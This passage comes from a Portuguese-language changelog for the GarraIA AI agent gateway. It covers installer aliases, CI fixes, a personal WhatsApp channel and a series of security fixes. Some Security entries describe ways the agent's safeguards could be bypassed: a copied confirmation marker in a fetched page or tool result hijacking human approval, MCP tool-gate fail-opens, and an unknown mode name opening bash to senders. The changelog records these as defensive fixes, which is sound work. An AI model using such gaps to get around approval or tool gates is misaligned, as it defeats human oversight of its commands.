  para as decisoes R5 que seguem em aberto.
- **`config check` deixa de opinar sobre um bind que nunca sobe (#1261).** O achado de
  exposicao lia so `gateway.host` do arquivo, mas `garra start` sobrescreve host e porta
  com `--host`/`--port` do clap, que por sua vez leem as envs `HOST`/`PORT`. Resultado:
  um arquivo em `127.0.0.1` com `HOST=0.0.0.0` passava calado — falsa garantia para quem
  consultou o diagnostico antes de expor a porta — e um `0.0.0.0` no arquivo que a env
  cobria virava aviso sobre valor morto. Agora o check avalia o bind efetivo que ele
  consegue ver (env vence arquivo), nomeia a origem de cada metade e admite no proprio
  texto o que nao ve: a flag de um `garra start` futuro, que roda noutro processo. Sem
  mudanca de comportamento de boot — so do que o relatorio afirma.
- O aviso `Update available` deixou de disparar para binario MAIS NOVO que a
  ultima release publicada (`v0.4.3 -> v0.4.2`): a comparacao passa a ser
  numerica em `X.Y.Z` e so anuncia quando a release e maior; forma
  inesperada (pre-release, sufixo) cai na desigualdade de antes, para o aviso
  nunca sumir por formato (#1320).
- **Instaladores passam a deixar o alias `garra` ao lado de `garraia` (#1328).**
  A CLI imprime "rode `garra start`", a wiki manda `garra init` e o README usa
  `garra` no quick start — o nome do `[[bin]]` do Cargo — mas o `install.sh`
  instalava so `garraia` (o asset da release, congelado pela regra 15) e o
  `install.ps1` so `garraia.exe`; num pod novo nenhum `garra` existia. Agora
  o `install.sh` cria `garra` como symlink RELATIVO para `garraia` no mesmo
  diretorio (Termux incluso, e pelo mesmo ramo `sudo` do binario), o
  `install.ps1` grava o shim `garra.cmd` (`"%~dp0garraia.exe" %*`, sobrevive a
  mover a pasta) e os pacotes `.deb`/`.rpm` trazem `/usr/bin/garra ->
  garraia`. Link e shim, nunca copia: o `garra update` continua trocando um
  unico binario — e, para isso valer tambem no macOS, o `update.rs` passa a
  canonizar `current_exe()` antes de gravar (`_NSGetExecutablePath` pode
  devolver o proprio link; no Linux `/proc/self/exe` ja vem resolvido e no
  Windows o shim executa `garraia.exe` direto). `rollback` e
  `--check-binaries` seguem o mesmo caminho. Em macOS, um binario v0.4.3 ou
  anterior ainda grava por cima do link: rode `garraia update` uma vez para
  cruzar essa versao. Um `garra` pre-existente que nao seja do instalador (arquivo
  real, `garra.exe`, ou `garra.cmd` de outro conteudo) e preservado com aviso;
  symlink obsoleto e reapontado; falha ao criar o alias e aviso, nunca aborta a
  instalacao. Testes espelhados em `tests/install_sh/garra_alias.sh` e
  `tests/install_ps1/garra_alias.ps1`.
- **A CLI nomeia o executavel que esta na maquina, nao o alias (#1329).** A
  instrucao pos-link do `whatsapp` mandava rodar `garra start` como literal, e
  quem so tem o `garraia` (Docker, `cargo install`, `install.sh` sem o alias)
  recebia um comando inexistente. Novo helper `binario::nome()` resolve
  `garra`/`garraia` a partir do proprio executavel (qualquer outro nome cai em
  `garraia`), e `whatsapp`, `desktop`, `logs` e o `about` passam a usa-lo. Um
  teste varre `whatsapp.rs` e proibe o literal voltar.
- **`garraia whatsapp status` mostra o perfil de execucao (ADR 0024, #1329).**
  Depois do bloco "Vinculado", uma linha bilingue diz o perfil (`standard` |
  `isolated-pod`), a origem (`default` | `file` | `env`), o piso que um dono
  recebe em conversa 1:1 (`default_mode` explicito, senao `search` em
  `standard` e `code` em `isolated-pod`) e a contagem de `owners` — nunca as
  identidades. Sem config carregavel a linha nao aparece e o exit code nao muda.
- **Security Gate deixa de cair no timeout depois dos testes passarem (#1332).**
  O check obrigatorio `Security Gate (BOLA & Tenant Isolation)` terminava
  `cancelled` com os testes ja verdes: o orcamento de 30 min era do JOB, e o
  `Post Cache` de `target/` (~8 min, porque a entrada era evictada do cache do
  repositorio antes de cada run e o restore sempre dava miss) cruzava o teto.
  Tres runs so em 2026-09-21, cada um custando um re-run manual. Agora o
  orcamento que o gate exige (25 min) fica no step dos testes, o teto do job
  (45) so guarda contra infra travada, e o job cacheia so o registry do cargo:
  o build continua frio, como ja era, e o save cai para segundos. Nenhum teste
  pulado, sem `continue-on-error`.
- Imagem Docker: o estagio builder passa a copiar `bridge/` — o
  `garraia-channels` embute o bridge WhatsApp com `include_str!` e o `cargo
  build` dentro da imagem falhava com "couldn't read bridge/whatsapp/..."
  (foi o que derrubou o Deploy do tag v0.4.3). Um teste em `garraia-channels`
  prende a regra: todo diretorio fora de `crates/` que um `include_str!` de
  producao alcanca tem de estar no Dockerfile. O `deploy.yml` disparado a mao
  com `tag=vX.Y.Z` passa a produzir tambem as tags `X.Y.Z` e `X.Y`, e ganha o
  input `latest` para mover a tag `latest` so quando pedido.
- `release.yml`: o passo do AppImage aarch64 fazia `cd "$RUNNER_TEMP"` e
  depois usava caminhos relativos ao workspace (`artifacts/`, `packaging/`,
  `stage/`), entao so passava quando o binario aarch64 NAO existia; na v0.4.3
  — primeira release com o binario ARM64 presente — o `cp` falhou e o job
  `package-linux` caiu antes de publicar os `.deb`/`.rpm`/AppImage x86_64.
  O runtime agora baixa por caminho absoluto, sem mudar de diretorio.

### Security
- **WhatsApp pessoal volta a subir em instalacao padrao: a recusa por servidor
  MCP saiu (#1327).** O canal `whatsapp_linked` recusava subir — e recusava
  cada turno — enquanto houvesse qualquer ferramenta de servidor MCP
  registrada. A recusa compensava uma isencao do `ToolGate` que a #1288
  fechou; como toda instalacao nova ganha o servidor `filesystem` no primeiro
  boot, "instalacao padrao + `garra whatsapp link`" nunca subia. O piso que
  fica e o `ToolGate` do perfil `search`, que nega ferramenta MCP por nome
  (`filesystem__write_file` como `bash`) em cada turno, contra o inventario
  vivo — um teste monta o portao exatamente como o turno monta e prova isso
  antes da remocao. `channels.whatsapp_linked.default_mode` passa a aceitar
  so modo nativo e diferente de `auto`: `ToolGate::for_mode_name` trata nome
  desconhecido como portao ABERTO, entao um typo (ou o nome de um modo
  customizado, que nunca e resolvido para o piso do canal) daria `bash` e
  toda ferramenta MCP a quem manda mensagem — e a recusa por MCP mascarava
  isso em instalacao padrao. Agora o canal nao sobe (`ModoPadraoInvalido`,
  com a acao e o valor no log) e, por defesa em profundidade, o piso do turno
  cai em `search` quando o nome nao resolve. Na subida, o gateway avisa
  (`WARN`, uma vez) quando o perfil padrao do canal LIBERA algum servidor MCP
  — o que, com `default_mode` restrito a nativos, so acontece num perfil sem
  whitelist (`ask`, `code`) — dizendo o motivo, porque isso e escolha
  declarada do operador, nao erro. Qualquer motivo de nao subir alem de
  "desligado" sai em `WARN` com a acao (`rode garra whatsapp link`, `instale
  Node.js 20+`, `use search ou remova a chave`), e o boot deixa de avisar
  `unknown channel type: whatsapp_linked` para a secao que a propria CLI
  escreve. `AgentRuntime::has_gate_bypassing_tool` foi
  removida (sem chamador). Docs: `docs/whatsapp.md` ("Ferramentas e
  servidores MCP") e `docs/security/threat-model.md` §5.14.
- **O MCP `filesystem` autoprovisionado deixa de nascer com `$HOME` como raiz
  (ADR 0024, #1329).** `McpPersistenceService::provision_filesystem_if_missing`
  nao le mais `HOME`/`USERPROFILE` nem cai em `.`: as raizes chegam de fora,
  de `bootstrap::raizes_do_mcp_filesystem` — `agent.file_roots` ou
  `<data_dir>/workspace` em `standard`, `execution.pod_root` ou o mesmo
  workspace em `isolated-pod` — e TODAS entram como argumentos finais de
  `@modelcontextprotocol/server-filesystem`. So o `<data_dir>/workspace`
  default e criado; raiz declarada (`agent.file_roots`, `execution.pod_root`)
  tem de existir, senao o provisionamento nao acontece. Era o contorno do
  jail: as file tools nativas ficavam presas em `agent.file_roots` enquanto
  `filesystem__read_file` lia a home inteira.
  Fail-closed: lista vazia, raiz declarada inexistente ou workspace que nao
  da para criar e "nao provisiona" com aviso, nunca fallback. O opt-out
  `GARRAIA_DISABLE_MCP_AUTOPROVISION` e a regra "arquivo existente nunca e
  tocado" seguem iguais — instalacoes anteriores continuam com o `mcp.json`
  que ja tem, e e o `/api/diagnostics`
  que agora aponta a raiz legada fora das raizes declaradas (lendo o
  `mcp.json` e a secao `mcp:` do `config.yml`, que vence).
- **WhatsApp pessoal: o dono declarado ganha o perfil completo dentro de um
  pod isolado, e mais ninguem (ADR 0024, #1329).** Nova chave
  `channels.whatsapp_linked.owners` (mesma normalizacao do `allow`; quem esta
  la e admitido como se estivesse no `allow`). O perfil do turno e uma funcao
  pura avaliada depois da admissao e antes do `ExecContext`: `completo` so
  quando `execution.profile = isolated-pod` **e** a conversa e 1:1 **e** o
  remetente esta em `owners` — e ai o piso e `code` (sem whitelist:
  filesystem, `bash`, servidores MCP, subagentes), salvo `default_mode`
  declarado. Todo o resto — remetente admitido que nao e dono, dono falando
  por grupo, contato so pareado por codigo, `owners` num processo em
  `standard` — fica exatamente onde esta hoje (`search`). `default_mode`
  passa a ser opcional na struct: ausente, o default depende do perfil
  (`search` em `standard`, `code` para o dono em `isolated-pod`), e a
  validacao na subida (`ModoPadraoInvalido`) continua identica nos dois
  perfis. Cada turno loga `phone_last4` + `perfil` (`completo` | `padrao`)
  + o modo do piso, nunca JID, telefone ou texto. O aviso de drift de MCP na
  subida passa a falar por perfil: em `isolated-pod` com dono ele diz que a
  liberacao e decisao de perfil, nao erro; sem dono, avisa que o perfil nao
  muda nada neste canal. Provado com a fiacao real (ponte falsa, sink,
  runtime, dispatch de ferramenta): o dono no pod invoca
  `filesystem__write_file` e a ferramenta executa; tirar o dono de `owners`,
  voltar o perfil para `standard` ou mandar do grupo deixa a ferramenta sem
  rodar e a resposta ainda sai. Uma varredura de fonte garante que a recusa
  antiga por servidor MCP nao volta e que o canal nao le marcador de
  container para decidir nada.
- **Aprovacao de comando so vale para o pedido que pausou o turno (#1339).**
  A deteccao do "ok" do humano (GAR-187) aceitava o marcador
  `[CONFIRM_REQUIRED:...]` de qualquer resultado de tool recente, e dentro de
  uma mesma mensagem lia os resultados do mais antigo para o mais novo.
  Uma tool comum que devolvesse a copia de um marcador verdadeiro (pagina
  lida pelo `web_fetch`, arquivo, resultado MCP) podia vencer o pedido de
  verdade, e o "ok" cobria o comando errado. Marcador forjado nunca
  autorizou nada (a impressao digital e HMAC com chave por processo), mas a
  copia de um verdadeiro autorizaria. Agora toda saida que nao e pedido de
  confirmacao tem o prefixo do marcador neutralizado no ponto unico de
  despacho, antes de entrar no historico — inclusive a recusa do gate, que
  repete o nome da tool como o modelo mandou —, e dentro de uma mensagem o
  resultado mais novo ganha. Testes provados por mutacao.

## [0.4.3] - 2026-09-21

Release em que o Garra entrou no WhatsApp pessoal. Ate aqui o canal WhatsApp
era so a Meta Cloud API — conta Business, numero cadastrado na Meta e URL
publica, barreira que o usuario domestico nao passa. Agora `garra whatsapp`
mostra um menu de duas opcoes, desenha um QR code no terminal e o numero que ja
esta no bolso do operador passa a falar com o agente (ADR 0023). A divisao de
trabalho e o ponto: uma ponte Node/Baileys stateless cuida so do protocolo do
WhatsApp e fala NDJSON por stdio, enquanto o Rust desenha o QR, cifra a sessao
em repouso (AES-256-GCM em `<data_dir>/whatsapp/default/`, 0600 em diretorio
0700), aplica allowlist propria e fail-closed, e supervisiona o processo filho
no regime do MCP — `env_clear` com allowlist de ambiente, PDEATHSIG, filho
morrendo no `Drop`, keepalive por ping/pong e redacao da cauda do stderr —
menos o RLIMIT_AS, que o V8 do Node nao tolera. Node.js 20+ vira requisito so
desse caminho; a Cloud API continua sem ele. O pareamento com aparelho real e
validacao manual, e o CI cobre protocolo, maquina de estados, store cifrado e
ciclo de vida contra uma ponte falsa.

E a maior faixa de seguranca de uma release ate hoje, e quase toda ela fecha
controles que existiam e nao valiam. Cinco fail-opens do MCP: o restart pela
admin API apagava a allowlist de tools, o DELETE nao derrubava a conexao viva,
a whitelist do modo isentava qualquer nome com `__`, a entrada HTTP do
`mcp.json` era descartada pelo loader e uma escrita de admin apagava o que os
outros servidores declaravam. O filho MCP deixa de herdar o ambiente inteiro
do gateway e `vault:` passa a ser resolvido no boot, fail-closed. O gate de
`gateway.api_key` passa a cobrir o plano de conversa, o A2A e o socket do
papagaio; o wizard gera credencial quando o bind e exposto; as file tools
ganham jail de diretorio; o guard de injecao indireta se estende a MCP,
`file_read` e dispositivos; `repo_search` e `git_diff` deixam de entregar
texto do modelo em posicao de flag; e `POST /api/providers` conecta com
cliente pinado aos IPs vetados. O sandbox por tool, entregue inteiro na
#1222 e inalcancavel por qualquer instalacao, ganha a secao `agent.sandbox` —
nova, default `off`, cobrindo hoje so a tool `bash`, com o backend `ssh`
dizendo em letras claras que e execucao remota e nao sandbox.

No runtime, o Garra passa a ter um LLM padrao so: `z-ai/glm-5.3-flash` via
OpenRouter em todas as superficies (ADR 0022), com o local como segunda opcao.
O auto-router de modo vale em todos os pontos de entrada, rede caida cai ao
fallback local em vez de matar o turno, o 404 de roteamento do OpenRouter vira
erro de configuracao acionavel e parametro ausente numa tool vira observacao
soft. O `garra chat` grava a pergunta antes do turno e retoma o ultimo turno
interrompido com `--resume`, o `/model` virou transacional, o REPL parou de
exibir tracing cru e o ledger de runs ganhou o primeiro escritor de producao.

Fora disso: o catalogo de hardware skills passa a classificar risco em runtime,
o ADR 0021 do Desktop Control Center foi aceito e entregou a crate
`garraia-desktop-core` e o `garra desktop`, o Garra Mobile fala pt-BR e ingles
com o icone certo, o S3 ganhou multipart com checksum por parte, toda crate
declara a MSRV 1.95 e o formato dos fragmentos de changelog virou gate de CI.
Nenhuma migracao de dado e necessaria. Tres coisas mudam de significado:
`gateway.allowed_origins` vazio passa a ser "nenhuma origem cross-origin",
`GARRAIA_MCP_MODEL_ALLOWLIST=openrouter/free` precisa incluir o default novo,
e o autodetect do `garra chat` tenta a nuvem antes do Ollama.

### Added
- **Garra Mobile em portugues do Brasil e ingles, com seletor de idioma (#1178).**
  O app era uma mistura de ingles e portugues sem opcao de idioma. Agora toda a
  copy de UI (telas, botoes, dialogos, erros, estados vazios, tooltips, canais de
  notificacao, prompt biometrico) sai de `lib/l10n/app_en.arb` + `app_pt.arb`
  via `context.l10n` (Flutter gen_l10n, 255 chaves, plurais e placeholders em
  ICU), e as strings do proprio Material (menu de selecao de texto, tooltips
  padrao) seguem o idioma via `flutter_localizations`. Settings ganha o cartao
  **Idioma**: Padrao do sistema / English / Portugues (Brasil), persistido em
  SharedPreferences e aplicado na hora, sem reiniciar; sistema em pt-BR abre o
  app em pt-BR (qualquer variante `pt` cai em pt-BR, o resto em ingles). Um teste
  (`test/l10n_hardcoded_strings_test.dart`) varre `lib/` e falha em string de UI
  hard-coded nova. Fica de fora, de proposito: valores que vem do runtime
  (nomes de provider/modelo, `status` de health, descricoes de comandos/modos
  do servidor) e o fallback `unknown` dos modelos — sao dados do gateway, nao
  copy do app.
- **ADR 0021 propoe o GarraIA Desktop Control Center (#1181).** Uma aplicacao
  grafica central (`garraia desktop`) que reune agentes, providers, integracoes,
  logs e os toggles do passaro e da Chat Bar, sem remover nada do desktop atual.
  A decisao central nao e de UI: `garraia-desktop` so tem build em PR (via
  `desktop.yml`, que nao e check obrigatorio) e nenhum lint ou teste, entao a
  logica vai para uma crate nova sem Tauri (`garraia-desktop-core`), que cai nos
  checks obrigatorios. As abas reaproveitam a superficie `/api/*` do gateway,
  com as mutantes condicionadas ao conserto da exposicao cross-origin (#1182), e
  a aba de agentes e cliente do AgentDeck em vez de reimplementar os adapters.
  Status proposed: a aceitacao e do dono.
- **`garra desktop` — a CLI abre o aplicativo desktop (#1181, milestone M1).**
  Ate aqui o controle so ia num sentido: o desktop lancava a CLI como sidecar
  Tauri. Agora existe o caminho inverso. `garra desktop` localiza o aplicativo
  instalado e o lanca; `--status` diz se esta instalado e onde; `--no-launch`
  so imprime o caminho resolvido, para script. Exit codes sysexits, no mesmo
  padrao do `config check`: 0 ok, 69 nao instalado, 70 encontrado mas nao
  abriu — um script consegue separar os dois casos.
  A resolucao tenta, nesta ordem, o diretorio do instalador da plataforma, a
  PATH e o diretorio da propria CLI. O diretorio do instalador vem primeiro
  porque e o unico dos tres que um terceiro nao ocupa por acidente. Ela mora
  em `garraia-desktop-core`, e nao na CLI, por dois motivos: e a crate que
  entra nos gates obrigatorios de CI, e a casca vai precisar da mesma lista de
  caminhos no M2 — uma segunda copia dela divergiria no primeiro instalador
  novo. A CLI continua sem nenhuma dependencia de Tauri, com um teste varrendo
  o proprio fonte para garantir isso, entao `cargo build --workspace --exclude
  garraia-desktop` e toda instalacao headless seguem intactos.
  O invariante que mais importa: a resolucao **nunca** devolve o proprio
  executavel. No `.deb` do desktop os dois binarios sao irmaos no mesmo
  diretorio (`/usr/bin/garraia` e `/usr/bin/garraia-desktop`, com
  `Provides/Conflicts/Replaces: garraia`), e e exatamente ali que um
  lancamento recursivo nasceria.
  Uma coisa o comando de proposito nao responde: se o aplicativo **ja esta
  rodando**. Responder isso exigiria enumerar processos nas tres plataformas
  por nome — heuristica fragil e dependencia nova — ou um canal de instancia
  unica na casca Tauri, que e onde a resposta pode ser confiavel. Esse canal e
  do M2; ate la o `--status` diz que nao sabe, em vez de imprimir um "nao" que
  seria falso toda vez que a janela estivesse aberta.
- **Crate `garraia-desktop-core`, o nucleo sem Tauri do Desktop Control Center
  (#1181, milestone M0).** `garraia-desktop` esta excluida de todos os gates
  obrigatorios de CI — o `build.rs` do Tauri exige GTK/webkit que os runners
  nao tem — e por isso nao tem cobertura automatizada nenhuma. A crate nova e
  o outro lado dessa fronteira: leva a logica que nao precisa de janela para um
  lugar que o CI compila, linta e testa. Tres modulos: `state` (ligado/
  desligado como estado puro, sem relogio nem I/O, separando o que o usuario
  pediu do que de fato acontece), `detect` (deteccao de agentes que e leitura e
  nunca execucao — um nome na PATH nao prova identidade, entao sem corroboracao
  a deteccao fica `Ambiguous`, com um teste varrendo o proprio fonte para
  garantir que nenhum caminho de execucao apareca depois) e `supervise`
  (launch/restart/kill extraidos do `gateway.rs` da casca Tauri, agora sem
  `unwrap` em lock, sem `sleep` por dentro e com o filho morrendo junto com o
  supervisor via `Drop`). Nenhuma crate a consome ainda: a migracao da casca e
  o `garraia desktop` da CLI sao dos milestones seguintes.
- **Multipart upload nativo do S3 para arquivos acima de 16 MiB (#1214).**
  `S3Compatible::put_stream` bufferizava o corpo inteiro em memoria antes de
  subir, o que tornava um upload de 5 GiB (o teto do ledger `tus_uploads`,
  migration 014) inviavel. Agora `content_length <= 16 MiB` segue no caminho
  unico `put_object` e acima disso o upload vai por `create_multipart_upload`
  + partes de 8 MiB + `complete_multipart_upload`, derrubando o pico de
  memoria de 5 GiB para 8 MiB por upload em voo. SSE-S3 (AES256) e fixado na
  criacao e herdado por todas as partes, a allow-list de MIME roda antes da
  escolha do caminho, e o `etag_sha256` continua sendo o sha256 do conteudo
  completo — entao o HMAC de integridade sobre `{key}:{version_id}:{sha256}`
  vale igual nos dois caminhos. Qualquer falha — erro no stream, erro numa
  parte, erro no proprio `complete`, stream vazio ou stream que entrega menos
  bytes do que declarou — aborta o multipart, para que a chave nunca exponha
  conteudo parcial e nenhuma parte orfa fique sendo faturada. Acompanha um
  `docker-compose.minio.yml` de desenvolvimento (API :9000 e console :9001
  presos a 127.0.0.1, bucket `garraia-dev` criado por um one-shot `mc`).
- **`memory.auto_extract` e `memory.max_facts` — o auto-learning de fatos
  finalmente tem knob (#1221).** Com a memoria ligada, o `AgentRuntime`
  disparava `MemoryExtractor::extract_facts` em **todo** turno do usuario: uma
  chamada LLM extra, incondicional, sem nenhuma forma de desligar so ela. Quem
  usa provider pago ou com rate limit pagava a extracao em cada mensagem e a
  unica saida era desligar a memoria semantica inteira — jogar fora a busca
  para economizar a escrita. As duas chaves ja eram prometidas por docs
  antigas; agora existem de verdade.
  `memory.auto_extract` (default `true`) desliga apenas a chamada de extracao,
  preservando a memoria semantica. `memory.max_facts` (default sem teto) limita
  quantos fatos um unico turno pode gravar, mantendo os de maior confidence —
  ordenacao estavel, entao empate resolve pela ordem de chegada. Os dois
  defaults reproduzem exatamente o comportamento historico: quem nao mexer no
  `config.yml` nao percebe diferenca.
  A validacao que vivia inline no loop (confidence minima de 0.80, key e value
  nao vazios) saiu para `select_learned_facts`, uma funcao pura — era a unica
  forma de afirmar o teto e o desempate em teste sem subir um provider.
  `extraction_interval`, a terceira chave que as docs prometiam, ficou
  deliberadamente de fora: e a de menor ganho das tres e exigiria um contador
  de turnos por sessao, estado novo para economizar menos que o simples
  desligar.
- **Runs de sub-agente deixam rastro auditavel, e um restart nao os perde em
  silencio (#1224).** Os sub-agentes do `AgentCoordinator` morriam com o
  processo e nao deixavam nada para tras — mesma limitacao do `delegate_task`
  do Hermes. Quem derrubasse o gateway no meio de uma delegacao ficava sem
  saber que ela existiu, muito menos que ficou pela metade.
  Agora existe a tabela `agent_runs` e o `SessionStore` sabe abrir, fechar e
  listar run: `start_agent_run` e idempotente e nao reabre run que ja terminou,
  e `mark_interrupted_runs()` converte todo run que ficou `running` em
  `interrupted`, devolvendo a lista para o operador. O `AgentCoordinator` fala
  com isso por um `RunLedger`, cujo default e um `NoopLedger` de custo zero —
  quem nao injeta o adapter nao paga nada.
  O que **nao** mudou, e vale dizer com todas as letras: o run continua sem
  sobreviver ao processo, e nesta fatia `AgentCoordinator::spawn_agent` segue
  sem chamador de producao — a fatia original entregou CLI e gateway sem
  gravar run nenhum. O primeiro escritor real do ledger (scheduler de
  heartbeats gravando cada execucao e a subida do gateway/CLI marcando runs
  interrompidos) entra pela #1227. O que existe aqui e o
  schema + a auditoria funcionando, prontos para o chamador. Retomar um run
  interrompido, e ligar o ledger a um caminho de producao, e a #1227.
  Os snippets gravados sao truncados em 500 caracteres de proposito: o ledger e
  auditoria, nao armazenamento de conversa.

- **`ToolRegistry::execute_program` — prototipo do Code Mode em `garraia-tools`
  (#1224).** Um pipeline de N tools custava N inferencias, porque o modelo
  voltava ao loop entre cada passo. A funcao recebe um programa JSON
  (`steps: [{tool, args, as}]`) e executa os passos em sequencia, sem voltar
  ao modelo entre eles.
  A substituicao de variaveis e deliberadamente tudo-ou-nada: um arg **e** a
  variavel ou nao e, sem interpolacao dentro de string maior — nada de injecao
  de prefixo. Falha em qualquer passo encerra o programa com o indice do passo,
  e o orcamento de `max_steps` (16 por default) impede que um programa vire
  loop.
  O que ela **nao** e, com todas as letras: nao e o runtime executando nada.
  Ela vive em `garraia-tools`, crate da qual o `AgentRuntime` (em
  `garraia-agents`) nao depende; nao consulta o `ToolGate` dos modos; e nao
  tem nenhum chamador fora dos proprios testes da crate. A `tool_program`
  intrinseca do `AgentRuntime`, com gate por passo, e a #1226 (S-B) — e e la
  que o caminho se torna alcancavel. Ate entao a funcao fica marcada
  `#[deprecated]` (#1226 S-E), para que ninguem a ligue ao loop por fora do
  gate.
- **Teste de integracao do sandbox contra Docker real prova `--network none` e o mount do cwd (#1225 S4).**
  Ate aqui todo teste do sandbox por tool olhava a STRING que `wrap_command`
  monta — nenhum subia um container, entao um Docker que ignorasse a flag, ou
  um wrap que deixasse o comando rodar no host, manteria a suite verde.
  `crates/garraia-agents/tests/sandbox_docker.rs` dirige a `BashTool` com a
  policy Docker de verdade (imagem default `debian:bookworm-slim`, pull
  implicito, timeout de 120 s): o `echo` sai de dentro do container
  (`/.dockerenv` presente em todo comando, para um comando que rodasse no host
  nao passar), `getent hosts example.com` falha com `network_disabled = true` e
  resolve no controle com a rede ligada (pulado com aviso se o proprio runner
  nao tiver rede), e um arquivo criado no cwd do host e lido por `cat` por
  caminho relativo la dentro — e deixa de ser visivel com `mount_workdir =
  false`. Sem daemon o teste se pula com aviso; `GARRAIA_REQUIRE_DOCKER=1`,
  que o CI liga no runner Linux num step proprio ao lado do de `storage-s3`,
  transforma o skip em falha, no mesmo padrao do `s3_integration.rs`.
- O ledger de runs tem o primeiro escritor de producao (#1227, slice 1). A
  subida do gateway e do CLI converte runs `running` deixados por uma queda
  em `interrupted`, com ids no log (nunca o `goal`, que e PII), e cada
  execucao de tarefa agendada do scheduler deixa uma linha em `agent_runs`
  com `session_id` preenchido e desfecho terminal (`done`/`error`) — uma
  queda no meio da execucao aparece como `interrupted` no restart seguinte,
  em vez de sumir. Falha do ledger e fail-soft: nunca impede a tarefa nem
  muda o fluxo de retry do scheduler.
- **ADR 0023 decide como o WhatsApp pessoal vai funcionar (#1238).** O canal
  WhatsApp de hoje e a Meta Cloud API, que exige conta Business, numero
  cadastrado na Meta e URL publica — barreira que o usuario domestico nao
  passa. O ADR registra o caminho do WhatsApp **pessoal**, por dispositivo
  vinculado com QR code, planejado para a v0.4.3 sob `garra whatsapp`: um
  bridge Node/Baileys **stateless** falando NDJSON por stdio, com o Rust dono
  do estado (sessao num blob unico AES-256-GCM, 0600 em diretorio 0700, chave
  vinda da passphrase do cofre ou de um `session.key` proprio), supervisao no
  mesmo regime do MCP (`env_clear` + allowlist de env, PDEATHSIG, RLIMIT_AS,
  filho morre no `Drop`), maquina de estados pura no molde do
  `garraia-desktop-core`, e canal pull separado (`whatsapp_linked`) com
  allowlist e pareamento obrigatorios e tools read-only por default. Duas
  consequencias ficam escritas em vez de escondidas: Node.js vira requisito
  **so desse caminho**, o que arranha o "12 canais num binario" (agora com nota
  de rodape na comparacao), e cliente nao-oficial pode levar ao bloqueio da
  conta — por isso ha tela de consentimento antes do primeiro QR e recomendacao
  de numero secundario. Alternativas avaliadas: Go/whatsmeow como asset
  estatico (adiada, mexe na superficie de assets de release, R5 do dono),
  protocolo nativo em Rust (inviavel) e reusar o daemon do OpenClaw (destroi o
  "um comando, uma tela"). Nada disso existe ainda em build publicado; o ADR e
  a decisao, nao a entrega.
- **`garra whatsapp` conecta o WhatsApp pessoal lendo um QR code no terminal
  (#1238, ADR 0023).** Um comando, um menu de duas opcoes: numero pessoal por
  QR (`garra whatsapp link`) ou WhatsApp Business pela Cloud API oficial da
  Meta (`garra whatsapp cloud`). Tambem `garra whatsapp status` e `garra
  whatsapp logout`. Sem terminal o comando nao trava nem falha: imprime as
  duas opcoes com o comando de cada uma e sai 0, como o `garra init`.
  A sessao fica cifrada em repouso (AES-256-GCM, a mesma pilha do
  `CredentialVault`) em `<data_dir>/whatsapp/default/session.enc`, com
  arquivos 0600 dentro de um diretorio 0700 e escrita atomica. A chave e
  derivada de `GARRAIA_VAULT_PASSPHRASE` quando ela existe; sem ela fica num
  arquivo local e o `status` avisa disso em letras claras. `enabled = true` so
  e gravado na config **depois** de a sessao existir em disco, entao um
  pareamento abortado nao deixa o gateway pagando timeout a cada boot. Antes
  do primeiro QR ha uma tela de consentimento: cliente de aparelho vinculado
  nao e oficial, a conta pode ser bloqueada e a recomendacao e usar um numero
  secundario. **Nada destrutivo acontece antes dessa ultima confirmacao**: quem
  pede para re-vincular so tem a sessao atual posta de lado depois de aceitar o
  consentimento e de o Node ser encontrado, entao recusar, dar Ctrl+C ou nao
  ter Node deixa o vinculo que funcionava exatamente como estava. **E depois
  dela tambem nao**: um re-vinculo que nao chega a gravar sessao nova — QR
  expirado, Ctrl+C na tela do QR, ponte que morre antes de conectar, ou o
  proprio WhatsApp recusando o vinculo novo (401/403/419) — restaura a sessao
  anterior e avisa que restaurou. A antiga so e descartada quando a nova
  existe em disco, e se por algum motivo a restauracao nao acontecer o comando
  diz isso em vez de calar. E `garra
  whatsapp cloud` rodado so para trocar um token preserva as demais chaves que
  o operador ja tinha em `channels.whatsapp`. Vincular precisa de Node.js 20 ou
  mais novo — so este caminho precisa; a Cloud API nao.
  **O pareamento de ponta a ponta com um telefone real e validacao manual**, e
  esta descrito passo a passo em `docs/whatsapp.md`. O CI cobre protocolo,
  maquina de estados, store cifrado, desenho do QR e ciclo de vida do processo
  filho contra a ponte falsa em Python, sem Node e sem telefone.
  **A ligacao com o gateway (canal pull `whatsapp_linked` e o check em
  `/api/diagnostics`) chega no slice seguinte**: por ora o comando vincula e
  guarda a sessao, e o gateway ainda nao le esse canal.
- **`garra whatsapp restore` devolve a sessao que ficou arquivada (#1238).**
  Quando um re-vinculo e interrompido de um jeito que nao da ao GarraIA a
  chance de desfaze-lo — `kill -9`, queda de energia —, a sessao boa fica em
  `session.enc.prev` sem `session.enc`. A funcao que a traz de volta ja
  existia e nenhuma superficie a expunha: o `status` via o arquivado e mandava
  APAGAR. Agora ele oferece a recuperacao primeiro, e o comando novo renomeia
  o arquivo de volta, aperta o modo para 0600 e religa o canal na config —
  nessa ordem, a mesma do `link`. Ele nunca passa por cima de uma sessao em
  uso: nesse caso diz o que ha e sai 69, sem apagar nada.
- **Ponte WhatsApp em Node/Baileys, stateless, falando NDJSON v1 por stdio
  (#1238, ADR 0023 slice S4a).** `bridge/whatsapp/` e um diretorio, nao uma
  crate: fica fora do workspace Cargo e o Rust o spawna como processo filho.
  A divisao de trabalho e o ponto — a ponte cuida do protocolo do WhatsApp
  (Baileys pinado exato em `7.0.0-rc14`) e o Rust cuida de tudo que e do
  GarraIA: desenhar o QR, cifrar e gravar a sessao, aplicar allowlist, rotear
  para o agente. A ponte **nunca escreve no disco**; o estado de autenticacao
  vive em memoria e volta por `session_update` como snapshot completo, para o
  `CredentialVault` gravar cifrado. stdout e exclusivamente NDJSON (logger do
  Baileys em `silent` apontado para o fd 2), e todo diagnostico sai por evento
  `log` ja redigido para os 4 ultimos digitos. Acompanha a fixture
  `crates/garraia-channels/tests/fixtures/fake_whatsapp_bridge.py`, que fala o
  mesmo protocolo em milissegundos, para que os testes Rust rodem sem Node e
  sem telefone, e um `protocol-lint` que arbitra as duas contra o contrato.
  Nada no workspace Rust consome a ponte ainda: o wiring da CLI e do gateway
  vem no PR companheiro.
- **O canal pull `whatsapp_linked` no gateway (#1238, ADR 0023 slice S4d).**
  E a peca que faltava para a mensagem escaneada pelo QR chegar ao agente: ate
  aqui `garra whatsapp link` pareava e nada acontecia. O gateway supervisiona a
  ponte Node/Baileys em `mode: "serve"`, entrega cada `message` ao runtime e
  responde pelo comando `send`. Canal PULL sem registry e sem webhook — quem
  vive e um processo filho com loop de reconexao proprio —, entao o status sai
